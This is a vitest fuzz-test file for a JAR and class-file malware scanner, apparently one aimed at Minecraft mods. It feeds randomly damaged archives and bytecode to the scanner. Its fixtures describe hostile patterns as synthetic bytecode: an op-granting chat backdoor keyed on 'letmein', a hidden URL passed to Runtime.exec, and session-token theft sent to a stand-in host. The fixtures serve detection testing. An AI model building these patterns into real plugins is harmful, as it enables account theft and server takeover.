// @vitest-environment node
import { describe, expect, it } from 'vitest';
import { buildClass } from '../test/classBuilder';
import { ascii, buildZip, signed } from '../test/zipBuilder';
import { isAnyReplyTo, isCompareMessage } from './compare/checkMessages';
import { compareClasses } from './compare/compareClasses';
import { createHandler } from './handleRequest';
import { parseClass } from './classfile/classFile';
import { taggedClass } from './classfile/fixtures/annotated.fixture';
import { pointClass } from './classfile/fixtures/java17.fixture';
import { shapeClass } from './classfile/fixtures/java21.fixture';
import { helloClass } from './classfile/fixtures/java25.fixture';
import { counterClass } from './classfile/fixtures/java8.fixture';
import { moduleInfoClass } from './classfile/fixtures/module.fixture';
import { defaultLimits } from './limits';
import { isWorkerMessage } from './messages';
import * as examples from './metadata/examples';
import { descriptorFormats } from './metadata/descriptor';
import { readDescriptor } from './metadata/readDescriptor';
import { walkCode } from './bytecode/instructions';
import { describeInstruction } from './contents/listing';
import { JarContents } from './contents/jarContents';
import { isReplyTo, type ContentsRequest } from './contents/protocol';
import { readClassFacts } from './extract/classFacts';
import { readMethodFlow } from './flow/methodFlow';
import { matchServer } from './rules/serverRules';
import { scanJar } from './scanJar';
import { codeClass, type CodeBuilder } from '../test/codeBuilder';

// src/ has no Node types on purpose
declare const process: { env: Record<string, string | undefined> };

// FUZZ_ROUNDS=100 runs 100 times longer
const rounds = Number(process.env.FUZZ_ROUNDS ?? 1);
const slowestMs = 1000;
const timeout = rounds * 30_000;

// mulberry32, seeded so failures can be repeated
function random(seed: number): (below: number) => number {
  let state = seed;
  return (below) => {
    state = (state + 0x6d2b79f5) | 0;
    let t = Math.imul(state ^ (state >>> 15), 1 | state);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) % below;
  };
}

function mutate(original: Uint8Array, seed: number): Uint8Array<ArrayBuffer> {
  const next = random(seed);
  let bytes = Uint8Array.from(original);
  for (let i = next(8); i >= 0 && bytes.length > 0; i--) {
    const at = next(bytes.length);
    switch (next(5)) {
      case 0:
        bytes[at] = (bytes[at] ?? 0) ^ (1 << next(8));
        break;
      case 1:
        bytes[at] = next(256);
        break;
      case 2:
        bytes.fill(0xff, at, at + 1 + next(8));
        break;
      case 3:
        bytes.copyWithin(at, next(bytes.length), next(bytes.length));
        break;
      case 4:
        if (next(4) === 0) bytes = bytes.slice(0, at);
        break;
    }
  }
  return bytes;
}

async function guarded<T>(label: string, run: () => T | Promise<T>): Promise<T> {
  const start = performance.now();
  try {
    const value = await run();
    expect(performance.now() - start, `${label} is slow`).toBeLessThan(slowestMs);
    return value;
  } catch (error) {
    throw new Error(`failed for ${label}`, { cause: error });
  }
}

const hiding = codeClass('A', {
  'a()V': (code) =>
    code
      .hiddenText('http://203.0.113.7/')
      .create('java/lang/StringBuilder')
      .text('moc.elpmaxe')
      .construct('java/lang/StringBuilder', '(Ljava/lang/String;)V')
      .call('java/lang/StringBuilder', 'reverse', '()Ljava/lang/StringBuilder;')
      .lambda('java/lang/Runtime', 'exec', '()V')
      .op(0xb1),
});

const listener = codeClass('L', {
  'on(Lorg/bukkit/event/player/AsyncPlayerChatEvent;)V': (code) =>
    code
      .text('letmein')
      .call('java/lang/String', 'equals', '(Ljava/lang/Object;)Z')
      .op(0x04)
      .call('org/bukkit/entity/Player', 'setOp', '(Z)V')
      .callStatic('org/bukkit/Bukkit', 'dispatchCommand')
      .op(0xb1),
});

const classes = {
  hiding,
  listener,
  counterClass,
  pointClass,
  shapeClass,
  helloClass,
  taggedClass,
  moduleInfoClass,
  built: buildClass(),
};

describe('damaged class files', () => {
  it.each(Object.entries(classes))('%s cut at every length', async (name, bytes) => {
    for (let length = 0; length < bytes.length; length++) {
      const result = await guarded(`${name} cut to ${length}`, () =>
        parseClass(bytes.subarray(0, length)),
      );
      expect(result.ok).toBe(false);
    }
  });

  it(
    'with random changes',
    async () => {
      let rejected = 0;
      let parsed = 0;
      for (const [name, bytes] of Object.entries(classes)) {
        for (let seed = 0; seed < 3000 * rounds; seed++) {
          const result = await guarded(`${name}, seed ${seed}`, () =>
            parseClass(mutate(bytes, seed)),
          );
          if (result.ok) {
            const facts = await guarded(`the code of ${name}, seed ${seed}`, () =>
              readClassFacts(result.classFile, { steps: 1_000_000 }),
            );
            await guarded(`the listener in ${name}, seed ${seed}`, () =>
              matchServer('L.class', result.classFile, facts),
            );
          }
          if (result.ok) parsed += 1;
          else rejected += 1;
        }
      }
      // make sure we got past the magic number
      expect(rejected).toBeGreaterThan(1000);
      expect(parsed).toBeGreaterThan(1000);
    },
    timeout,
  );
});

it(
  'random instructions',
  async () => {
    let worked = 0;
    for (let seed = 0; seed < 3000 * rounds; seed++) {
      const next = random(seed);
      // mostly instructions that push values, so calls have something to work on
      const common = [0x03, 0x04, 0x10, 0x12, 0x59, 0x5c, 0x99, 0xa7, 0xb6, 0xb7, 0xb8, 0xbc, 0x54];
      const bytes = Array.from({ length: 50 + next(400) }, () =>
        next(2) ? (common[next(common.length)] ?? 0) : next(next(2) ? 12 : 256),
      );
      const parsed = parseClass(
        codeClass('A', {
          'a()V': (code) => code.hiddenText('example').op(...bytes),
        }),
      );
      if (!parsed.ok) throw new Error(parsed.message);
      const { texts } = await guarded(`instructions, seed ${seed}`, () =>
        readClassFacts(parsed.classFile, { steps: 1_000_000 }),
      );
      worked += texts.length;
      const code = parsed.classFile.methods[0]?.attributes.find(({ kind }) => kind === 'Code');
      if (code?.kind !== 'Code') throw new Error('no code');
      const context = { ...parsed.classFile, bootstraps: [] };
      await guarded(`the flow, seed ${seed}`, () => readMethodFlow(code, 0, '()V', context));
      await guarded(`the listing, seed ${seed}`, () =>
        walkCode(code.code, (at) => describeInstruction(parsed.classFile, code.code, at)),
      );
    }
    expect(worked).toBeGreaterThan(1000);
  },
  timeout,
);

it(
  'damaged classes that hand a token from one to the next',
  async () => {
    const text = 'Ljava/lang/String;';
    const user = 'net/minecraft/client/User';
    const parts = [
      codeClass('A', {
        [`<init>(${text})V`]: (code) => code.op(0x2a, 0x2b).putField('A', 'a', text).op(0xb1),
        'run()V': (code) =>
          code
            .text('https://files.example.invalid/')
            .op(0x2a)
            .getField('A', 'a', text)
            .callStatic('B', 'send', `(${text}${text})V`)
            .op(0xb1),
      }),
      codeClass('B', {
        'go()V': (code) =>
          code
            .create('A')
            .op(0x01)
            .call(user, 'getAccessToken', `()${text}`)
            .construct('A', `(${text})V`)
            .lambda('B', 'go', '()V')
            .op(0x57, 0x57, 0xb1),
        [`static send(${text}${text})V`]: (code) =>
          code
            .create('java/net/URL')
            .op(0x2a, 0x2b)
            .concat('\u0001?\u0001', `(${text}${text})${text}`)
            .construct('java/net/URL', `(${text})V`)
            .call('java/net/URL', 'openStream', '()Ljava/io/InputStream;')
            .op(0x57, 0xb1),
      }),
    ];
    let followed = 0;
    for (let seed = 0; seed < 1500 * rounds; seed++) {
      const entries = parts.map((bytes, i) => ({
        ...{ name: `${i}.class`, stored: true },
        data: seed % 3 === i ? Uint8Array.from(bytes) : mutate(bytes, seed + i),
      }));
      const file = new Blob([await buildZip(entries)]);
      const { findings } = await guarded(`token, seed ${seed}`, () =>
        scanJar(file, defaultLimits, () => undefined),
      );
      followed += findings?.some(({ link }) => link === 'flow') ? 1 : 0;
    }
    expect(followed).toBeGreaterThan(50);
  },
  timeout,
);

it(
  'damaged metadata files, read as every format',
  async () => {
    for (const [name, source] of Object.entries(examples)) {
      for (let seed = 0; seed < 300 * rounds; seed++) {
        const bytes = mutate(ascii(source), seed);
        for (const format of descriptorFormats) {
          await guarded(`${name} as ${format}, seed ${seed}`, () =>
            readDescriptor('x', format, bytes),
          );
        }
      }
    }
  },
  timeout,
);

it(
  'damaged classes that call and decode each other',
  async () => {
    const signature = '(Ljava/lang/String;)Ljava/lang/String;';
    const table = '[Ljava/lang/String;';
    const call = (code: CodeBuilder) =>
      code
        .text('a%c&')
        .callStatic('B', 'd', signature)
        .callStatic('A', 'b')
        .getStatic('B', 'T', table)
        .op(0x03, 0x32)
        .callStatic('B', 'd', signature)
        .op(0xb1);
    const fill = (code: CodeBuilder) =>
      call(code.table(['a%c&', 'x|y']).op(0x59, 0x03, 0x5f, 0x53).putStatic('B', 'T', table));
    const decoder = (code: CodeBuilder) =>
      code
        .create('java/lang/String')
        .op(0x2a)
        .call('java/lang/String', 'toCharArray', '()[C')
        .op(0x59, 0x03, 0x5c, 0x34, 0x10, 0x2a, 0x82, 0x92, 0x55) // c[0] ^= 42
        .construct('java/lang/String', '([C)V')
        .op(0xb0);
    const parts = [
      codeClass('A', { 'a()V': call, 'static b()V': call }, { parent: 'B', interfaces: ['A'] }),
      codeClass('B', { '<clinit>()V': fill, [`static d${signature}`]: decoder }, { parent: 'A' }),
    ];
    let decoded = 0;
    for (let seed = 0; seed < 1500 * rounds; seed++) {
      const entries = parts.map((bytes, i) => ({
        ...{ name: `${i}.class`, stored: true },
        // mostly change only one of the two, or neither finds the other
        data: seed % 3 === i ? Uint8Array.from(bytes) : mutate(bytes, seed + i),
      }));
      const services = { name: 'META-INF/services/x', data: ascii('A\nB\n') };
      const file = new Blob([await buildZip([services, ...entries])]);
      const { findings } = await guarded(`classes, seed ${seed}`, () =>
        scanJar(file, defaultLimits, () => undefined),
      );
      decoded += findings?.some(({ id }) => id === 'OBF-003') ? 1 : 0;
    }
    expect(decoded).toBeGreaterThan(50);
  },
  timeout,
);

async function readAll(contents: JarContents): Promise<void> {
  const ask = async (question: ContentsRequest) => {
    const reply = await contents.answer(question);
    if (reply) expect(isReplyTo(question.type, structuredClone(reply))).toBe(true);
    return reply;
  };
  await ask({ type: 'entries', query: '', from: 0 });
  await ask({ type: 'texts', query: '', hidden: false, from: 0 });
  for (let entry = 0; entry < Math.min(5, contents.index.entries.length); entry++) {
    await ask({ type: 'text', entry });
    await ask({ type: 'class', owner: 'Counter', member: 'x()V', from: entry });
    if (!(await ask({ type: 'class', entry }))) continue;
    for (const members of ['fields', 'methods'] as const) {
      await ask({ type: 'members', entry, members, from: 0 });
    }
    for (let method = 0; method < 5; method++) await ask({ type: 'code', entry, method, from: 0 });
  }
}

describe('damaged archives', () => {
  const build = async () => {
    const inner = await buildZip([{ name: 'Hello.class', data: helloClass }]);
    return buildZip(
      [
        { name: 'Counter.class', data: counterClass },
        { name: 'lib.jar', data: inner, stored: true },
        ...(await signed([{ name: 'a.txt', data: ascii('text') }])),
        { name: 'a.png', data: ascii('\u0089PNG') },
        { name: 'Hello.class', data: helloClass, descriptor: 'signed' },
        { name: 'big.bin', data: new Uint8Array(3000), zip64: true },
      ],
      { zip64End: true },
    );
  };
  const scan = async (label: string, bytes: Uint8Array<ArrayBuffer>) => {
    const contents = new JarContents(defaultLimits);
    const result = await guarded(label, () =>
      scanJar(new Blob([bytes]), defaultLimits, () => undefined, contents),
    );
    await guarded(`the contents of ${label}`, () => readAll(contents));
    expect(isWorkerMessage({ type: 'result', result })).toBe(true);
    return result;
  };

  it(
    'cut at every length',
    async () => {
      const bytes = await build();
      expect((await scan('whole', bytes)).problems).toEqual([]);
      for (let length = 0; length < bytes.length; length++) {
        expect((await scan(`cut to ${length}`, bytes.slice(0, length))).problems).not.toEqual([]);
      }
    },
    timeout,
  );

  it(
    'with random changes',
    async () => {
      const bytes = await build();
      let classCount = 0;
      for (let seed = 0; seed < 1500 * rounds; seed++) {
        classCount += (await scan(`seed ${seed}`, mutate(bytes, seed))).classes;
      }
      expect(classCount).toBeGreaterThan(500);
    },
    timeout,
  );

  it(
    'with random changes near the end, where the directory is',
    async () => {
      const bytes = await build();
      const tail = 500;
      for (let seed = 0; seed < 1500 * rounds; seed++) {
        const changed = mutate(bytes.subarray(bytes.length - tail), seed);
        const whole = new Uint8Array(bytes.length - tail + changed.length);
        whole.set(bytes.subarray(0, bytes.length - tail));
        whole.set(changed, bytes.length - tail);
        await scan(`tail seed ${seed}`, whole);
      }
    },
    timeout,
  );
});

describe('comparing damaged files', () => {
  it(
    'two classes of which one or both have random changes',
    async () => {
      let differences = 0;
      for (const [name, bytes] of Object.entries(classes)) {
        for (let seed = 0; seed < 1000 * rounds; seed++) {
          const before = parseClass(seed % 2 ? bytes : mutate(bytes, seed));
          const after = parseClass(mutate(bytes, seed + 1));
          if (!before.ok || !after.ok) continue;
          const found = await guarded(`${name}, seed ${seed}`, () =>
            compareClasses(before.classFile, after.classFile),
          );
          differences += found?.members.length ?? 0;
        }
      }
      expect(differences).toBeGreaterThan(500);
    },
    timeout,
  );

  it(
    'two archives',
    async () => {
      const lambdas = codeClass('L', {
        'a()V': (code) => code.lambda('L', 'lambda$a$0', '()V').op(0x57, 0xb1),
        'static lambda$a$0()V': (code) => code.text('http://203.0.113.7/').op(0x57, 0xb1),
      });
      const inner = await buildZip([{ name: 'Hello.class', data: helloClass, stored: true }]);
      const bytes = await buildZip([
        { name: 'L.class', data: lambdas, stored: true },
        { name: 'lib-1.0.jar', data: inner, stored: true },
        { name: 'META-INF/MANIFEST.MF', data: ascii('Main-Class: L\n'), stored: true },
        { name: 'META-INF/services/x', data: ascii('L\n'), stored: true },
      ]);
      let compared = 0;
      for (let seed = 0; seed < 1500 * rounds; seed++) {
        const messages: unknown[] = [];
        const handle = createHandler((message) => messages.push(message));
        const files = [bytes, mutate(bytes, seed)].map((data) => new File([data], 'a.jar'));
        const [first, second] = seed % 2 ? files : files.reverse();
        if (!first || !second) throw new Error('no files');
        await guarded(`archives, seed ${seed}`, () =>
          handle({ type: 'compare', files: [first, second] }),
        );
        const last = messages.at(-1);
        expect(isCompareMessage(last), `seed ${seed}: ${JSON.stringify(last)}`).toBe(true);
        expect(last).toMatchObject({ type: 'compared' });
        for (const type of ['changed-files', 'changed-classes', 'new-texts'] as const) {
          const question = { type, query: '', filter: 'main', from: 0 } as const;
          await handle({ type: 'contents', id: 1, question });
          const reply = messages.at(-1) as { reply: unknown };
          if (reply.reply !== null) {
            expect(isAnyReplyTo(type, structuredClone(reply.reply))).toBe(true);
            compared += 1;
          }
        }
      }
      expect(compared).toBeGreaterThan(1000);
    },
    timeout,
  );
});
